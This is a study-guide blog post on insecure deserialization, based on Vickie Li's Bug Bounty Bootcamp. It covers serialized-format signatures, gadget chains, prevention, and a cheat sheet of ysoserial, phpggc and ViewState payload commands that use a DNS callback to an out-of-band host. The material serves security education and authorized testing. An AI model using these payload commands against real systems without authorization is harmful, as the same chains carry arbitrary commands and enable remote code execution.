---
mermaid: true
title: "Bug Bounty Bootcamp: Part 14 - Insecure Deserialization"
date: 2026-12-28 09:00:00 +0200
categories: [Cyber Security, Web Security]
tags: [bug-bounty, bug-bounty-bootcamp, insecure-deserialization, gadget-chains, rce, java, php, web-security, vickie-li]
description: "When rebuilding an object runs your code. A study guide built from Chapter 14 of Vickie Li's Bug Bounty Bootcamp: what serialization and deserialization are, why deserializing untrusted data is dangerous, recognizing serialized formats, gadget chains in Java/PHP/Python/.NET/Ruby, finding and exploiting the bug (ysoserial, phpggc), impact from object injection to RCE, and the fix — never deserialize untrusted input. Expanded with diagrams and hands-on practice."
image:
  path: /assets/images/posts/bug-bounty-bootcamp/part-14-cover.png
  alt: "Bug Bounty Bootcamp Part 14 - Insecure Deserialization"
series: "Bug Bounty Bootcamp"
toc: true
---

Applications **serialize** objects — turn them into a byte string to store or transmit — and later **deserialize** them back into live objects. The danger: if an app deserializes data an attacker controls, the attacker can craft input that, as it's rebuilt, abuses the application's own classes to do something harmful — often **remote code execution**. This part explains serialization, why deserializing untrusted data is so dangerous, how to recognize serialized formats, how **gadget chains** work across languages, how to find and exploit the bug with tools like **ysoserial** and **phpggc**, and the only reliable fix.

---

> **About this series.** I bought my own copy of *Bug Bounty Bootcamp* by Vickie Li (No Starch Press) and wrote these notes in my own words while studying it — a free, independent summary I'm sharing in the hope it helps someone getting into bug bounty. It is **not** a substitute for the book, which goes much deeper: if these notes help you, [buy a copy](https://nostarch.com/bug-bounty-bootcamp) and support the author. Everything here is for education and **authorized** testing only — test only systems you own or have explicit permission to test.
{: .prompt-info }

## Key Takeaways

- **Serialization** converts an object to a storable/transmittable form; **deserialization** reconstructs it. Deserializing **untrusted** data is the vulnerability.
- Native (language-specific) serialization formats are the dangerous ones because they can **instantiate arbitrary classes and trigger their methods** during reconstruction.
- A **gadget chain** strings together classes already present in the app/dependencies so that deserialization reaches a dangerous "sink" (code execution, file write, SSRF).
- Recognize serialized blobs: Java (`rO0` base64 / `AC ED` bytes), PHP (`O:8:"..."`), Python pickle, .NET (`BinaryFormatter`), Ruby (`Marshal`).
- Impact is frequently **RCE**; also object injection, auth bypass, SSRF and DoS.
- Tools: **ysoserial** (Java), **ysoserial.net**, **phpggc** (PHP) generate ready-made gadget payloads.
- The fix: **don't deserialize untrusted input**; use data-only formats (JSON) with strict schemas, integrity checks, and allowlisted types.

---

## What are serialization and deserialization?

To save an object to disk, put it in a cookie, or send it to another service, a program serializes it into a flat representation. Later it deserializes that representation back into a working object. The problem is that native serialization formats don't just carry *data* — they carry **which class** to build and can invoke lifecycle methods (magic methods / callbacks) while rebuilding. If an attacker supplies the serialized blob, they influence *which objects get created and which methods run*.

```mermaid
flowchart LR
    OBJ["Live object"] --> SER["Serialize -> byte string"]
    SER --> STORE["Cookie / file / message / param"]
    STORE --> DES["Deserialize"]
    DES --> REBUILD["Rebuild object + run<br/>magic/callback methods"]
    REBUILD -->|"attacker-controlled input"| DANGER["Reaches dangerous code via gadget chain"]
```

> **Deserialization ≠ parsing JSON.** Reading JSON into a plain map is data-only and safe. Native deserialization (Java `readObject`, PHP `unserialize`, Python `pickle.loads`, Ruby `Marshal.load`, .NET `BinaryFormatter`) reconstructs typed objects and can execute code paths — that's the risky kind.
{: .prompt-info }

---

## What is a gadget chain?

The attacker rarely gets to run arbitrary code directly. Instead they assemble a **gadget chain**: a sequence of methods on classes that already exist in the application or its libraries. Each "gadget" does something innocuous alone, but chained — triggered automatically during deserialization — they reach a **sink** like `Runtime.exec`, a template evaluator, a file write, or a network call.

```mermaid
flowchart LR
    DES["Deserialize attacker blob"] --> G1["Gadget 1 (entry: magic method)"]
    G1 --> G2["Gadget 2 (passes data along)"]
    G2 --> G3["Gadget 3 ..."]
    G3 --> SINK["Sink: exec / write / SSRF"]
    SINK --> IMPACT["RCE / file write / etc."]
```

Because gadgets come from real libraries (Apache Commons Collections in classic Java chains, various PHP framework classes, etc.), the attacker's payload is just serialized data that happens to wire those gadgets together. Tools precompute known chains so you don't have to find them by hand.

---

## How do you recognize serialized data?

| Language | Tell-tale signs |
| --- | --- |
| **Java** | Base64 starting `rO0AB`; raw bytes start `AC ED 00 05` |
| **PHP** | `O:8:"ClassName":N:{...}`, `a:2:{...}` (arrays) |
| **Python** | pickle opcodes; often base64; starts with `\x80` |
| **.NET** | `BinaryFormatter`/`ObjectStateFormatter`; `AAEAAAD` base64 (ViewState) |
| **Ruby** | `Marshal` data; starts `\x04\x08` |
| **Generic** | Any opaque blob in a cookie, hidden field, `token`, `state`, or body that round-trips object state |

Hunt these in cookies, hidden form fields, `Authorization`/custom headers, API bodies, cache entries, and message-queue payloads. Anything that looks like an app's internal object state crossing the trust boundary is a candidate.

---

## How do you find and exploit it?

1. **Spot a serialized blob** crossing the boundary (see table) and confirm the app deserializes it (tampering breaks it in a format-specific way).
2. **Identify the language/format and framework** to know which gadget chains might apply.
3. **Generate a payload** with the right tool for a safe, observable action first (e.g. a DNS/HTTP callback) to confirm execution, then a minimal proof.
4. **Confirm out-of-band** when there's no direct output — a Collaborator callback proves code ran.

```mermaid
flowchart LR
    FIND["Find serialized blob"] --> FMT["Identify format + framework"]
    FMT --> TOOL["ysoserial / phpggc / ysoserial.net"]
    TOOL --> SAFE["Payload = benign callback first"]
    SAFE --> OBS{"Callback received?"}
    OBS -->|"Yes"| RCE["Deserialization RCE confirmed"]
    OBS -->|"No"| OTHER["Try other gadget chains / object injection"]
```

- **ysoserial** — generates Java gadget-chain payloads (`java -jar ysoserial.jar CommonsCollections5 'cmd'`).
- **phpggc** — generates PHP gadget chains for many frameworks.
- **ysoserial.net** — .NET equivalents (including ViewState when the machine key is known/weak).

> **Prove execution the safe way.** Use a payload that makes an out-of-band callback (DNS/HTTP to your Collaborator) or a harmless, reversible effect — not a destructive command — to confirm RCE. That's enough to demonstrate critical impact without touching the system's data.
{: .prompt-warning }

---

## What's the impact?

```mermaid
flowchart LR
    DESER["Insecure deserialization"] --> RCE["Remote code execution"]
    DESER --> OBJINJ["Object injection<br/>(alter app logic/state)"]
    DESER --> AUTH["Auth bypass<br/>(forge privileged object)"]
    DESER --> SSRF2["SSRF / file read via gadgets"]
    DESER --> DOS["DoS (resource exhaustion)"]
```

- **RCE** is the headline outcome and why this class is almost always critical.
- **Object injection** lets an attacker set fields/state the app trusts — escalating privileges, bypassing auth, or corrupting logic even without full RCE.
- **SSRF, file read/write, and DoS** are reachable through specific gadgets.

---

## How is insecure deserialization prevented?

```mermaid
flowchart TD
    IN["Incoming data"] --> AVOID["Don't deserialize untrusted input<br/>(best)"]
    IN --> JSON["Use data-only formats (JSON)<br/>with strict schema"]
    JSON --> ALLOW["If native needed: allowlist classes,<br/>no arbitrary types"]
    ALLOW --> INTEG["Integrity check (HMAC) +<br/>least privilege + patching"]
    AVOID --> SAFE["No attacker-controlled object graph rebuilt"]
```

- **Don't deserialize untrusted data** with native serializers — this is the only robust fix.
- **Prefer data-only formats** (JSON) parsed into simple structures with a strict schema, not reconstructed objects.
- **If native deserialization is unavoidable**, use a strict **type allowlist** (look-ahead deserialization) so only expected classes can be instantiated, and keep dependencies patched to remove known gadgets.
- **Add integrity protection** — sign serialized blobs (HMAC) so attackers can't tamper — and run with least privilege to limit blast radius.

---

## Tools of the Trade

| Tool | Language / role |
| --- | --- |
| **ysoserial** | Java gadget-chain payload generator |
| **ysoserial.net** | .NET payloads incl. `ViewState` (with known/weak machine key) |
| **phpggc** | PHP gadget chains for many frameworks (Laravel, Symfony, WordPress…) |
| **GadgetProbe** (Burp) | Remotely fingerprints which classes exist on a Java classpath |
| **Java Deserialization Scanner** (Burp) | Detects + exploits Java deserialization |
| **Freddy** (Burp) | Detects deserialization across Java/.NET |
| **marshalsec** | Java JNDI/gadget tooling |
| **interactsh** | Confirms execution out-of-band |

```mermaid
flowchart LR
    BLOB["Spot serialized blob (cookie/field/body)"] --> FP["Identify format (rO0/O:/pickle/AAEAAAD)"]
    FP --> PROBE["GadgetProbe: which gadget libs are present?"]
    PROBE --> GEN["ysoserial / phpggc / ysoserial.net"]
    GEN --> SAFE["Payload = interactsh callback first"]
    SAFE --> HIT{"Callback?"}
    HIT -->|"Yes"| RCE["Deserialization RCE confirmed"]
    HIT -->|"No"| OTHER["Other chain / object-injection"]
```

> **Probe the classpath before guessing chains.** Burp's GadgetProbe tells you which libraries (and thus which gadget chains) are actually loaded on a Java target, so you pick a chain that will work instead of blindly trying every ysoserial payload.
{: .prompt-tip }

---

## Command & Payload Cheat Sheet

Recognize the format by its signature:

```
Java    : base64 starting "rO0AB"  / raw bytes AC ED 00 05
PHP     : O:8:"ClassName":1:{...}  /  a:2:{...}
Python  : pickle, often base64, starts \x80
.NET    : base64 "AAEAAAD....."  (BinaryFormatter / ViewState)
Ruby    : Marshal, starts \x04\x08
```

Generate payloads (use a benign OOB callback as the command, not destruction):

```bash
# Java
java -jar ysoserial.jar CommonsCollections5 'nslookup x.oast.fun' | base64 -w0

# PHP (pick the chain matching the framework phpggc lists)
phpggc Laravel/RCE1 system 'nslookup x.oast.fun' -b   # base64 output

# .NET
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "nslookup x.oast.fun"
```

Confirm safely out-of-band (interactsh / Collaborator): a DNS/HTTP hit from the target proves code ran — stop there. Also test **object injection** (set trusted fields in the object graph) when a full gadget-chain RCE isn't available.

Check .NET `__VIEWSTATE` when MAC validation is off or the machine key leaks:

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  --generator=<__VIEWSTATEGENERATOR> --validationkey=<KEY> --validationalg=SHA1 \
  -c "nslookup x.oast.fun"
```

---

## Good Practice and Common Pitfalls

- **Learn to spot serialized blobs** by their signatures — most of the find is recognition.
- **Match the gadget chain to the framework** present; a chain needs the right classes on the classpath.
- **Confirm with a benign callback**, then stop — you don't need a destructive payload to prove critical impact.
- **Don't ignore object injection** — not every deserialization bug is RCE, but forging a trusted object can still be severe.
- **Check ViewState/`__VIEWSTATE`** on .NET apps when MAC validation is off or the machine key leaks.
- **Report precisely** — the blob, the format, the gadget chain used, and the observed proof of execution.

---

## Hands-On Practice

- Complete PortSwigger Academy **insecure deserialization** labs (PHP object injection and Java gadget chains).
- Identify serialized data in a cookie/hidden field and determine its language from the signature bytes.
- Generate a Java payload with **ysoserial** for a benign callback and confirm execution out-of-band in a lab.
- Use **phpggc** to craft a PHP object-injection payload against a vulnerable framework lab.
- Refactor a vulnerable endpoint to accept **JSON with a strict schema** instead of native deserialization and verify the exploit fails.

---

## Frequently Asked Questions

**What exactly is insecure deserialization?**  
It's when an application reconstructs objects from data that an attacker can control, using a native serialization format that rebuilds typed objects and can trigger their methods during reconstruction. Because the attacker influences which classes are instantiated and which code paths run, they can craft input that drives the application's own classes toward a harmful action — most often remote code execution. The vulnerability is in trusting serialized input, not in serialization itself.

**Isn't parsing JSON a form of deserialization — is that dangerous too?**  
Parsing JSON into plain maps, arrays, and primitives is data-only and generally safe, because nothing instantiates arbitrary application classes or runs their lifecycle methods. The dangerous kind is native deserialization — Java `readObject`, PHP `unserialize`, Python `pickle.loads`, Ruby `Marshal.load`, .NET `BinaryFormatter` — which rebuilds rich object graphs and can execute code during reconstruction. The risk comes from the format's power, so prefer data-only formats with strict schemas.

**What is a gadget chain and why do attackers need one?**  
Deserialization rarely lets you run code directly; instead it lets you instantiate objects and trigger their methods. A gadget chain is a sequence of methods on classes that already exist in the app or its libraries, wired together so that the automatic callbacks fired during deserialization flow from an innocuous entry point to a dangerous sink like command execution or a file write. Attackers reuse known chains (from libraries like Apache Commons Collections) rather than discovering new ones each time, which is what tools like ysoserial and phpggc automate.

**How do I confirm deserialization RCE without damaging the target?**  
Generate a payload whose effect is observable but harmless — typically an out-of-band callback that makes the server perform a DNS or HTTP request to your Burp Collaborator. If the callback arrives, code ran, and that's sufficient to prove critical impact. Avoid destructive commands; you don't need to read data or modify the system to demonstrate the vulnerability, and a benign callback is both safer and cleaner to report.

**What's the correct way to fix it?**  
The robust fix is to not deserialize untrusted input with native serializers at all — accept data-only formats like JSON and parse them into simple structures validated against a strict schema. When native deserialization is genuinely required, restrict it with a type allowlist (look-ahead deserialization) so only expected classes can be built, keep dependencies patched to remove known gadget classes, sign serialized blobs with an HMAC so they can't be tampered with, and run the service with least privilege to contain any residual risk.

---

## Related

- **[Part 13: Server-Side Request Forgery](/posts/bug-bounty-bootcamp-part-13-server-side-request-forgery-ssrf/)** — reachable as a gadget sink and a frequent SSRF source.
- **[Part 18: Remote Code Execution](/posts/bug-bounty-bootcamp-part-18-remote-code-execution/)** — the outcome most deserialization bugs drive toward.
- **[Part 15: XML External Entity (XXE)](/posts/bug-bounty-bootcamp-part-15-xml-external-entity-xxe/)** — the next injection class, into XML parsers.

---

## References

* [Bug Bounty Bootcamp — Vickie Li (No Starch Press)](https://nostarch.com/bug-bounty-bootcamp) — the book this series is built from.
* [HackTricks — Deserialization](https://book.hacktricks.xyz/pentesting-web/deserialization) — per-language signatures and chains.
* [PayloadsAllTheThings — Insecure Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)
* [PortSwigger — insecure deserialization labs](https://portswigger.net/web-security/all-labs#insecure-deserialization)
* [HackerOne Hacktivity](https://hackerone.com/hacktivity) — disclosed deserialization-RCE reports.
* [OWASP — Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
* [PortSwigger — Insecure deserialization](https://portswigger.net/web-security/deserialization)
* [ysoserial](https://github.com/frohoff/ysoserial) · [phpggc](https://github.com/ambionics/phpggc) · [ysoserial.net](https://github.com/pwntester/ysoserial.net)
* [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html)

---

Deserialization abuses a parser that rebuilds *objects*. The next bug abuses a parser that resolves *entities*: **XML External Entity (XXE)** injection, where a crafted XML document reads server files and reaches internal services.
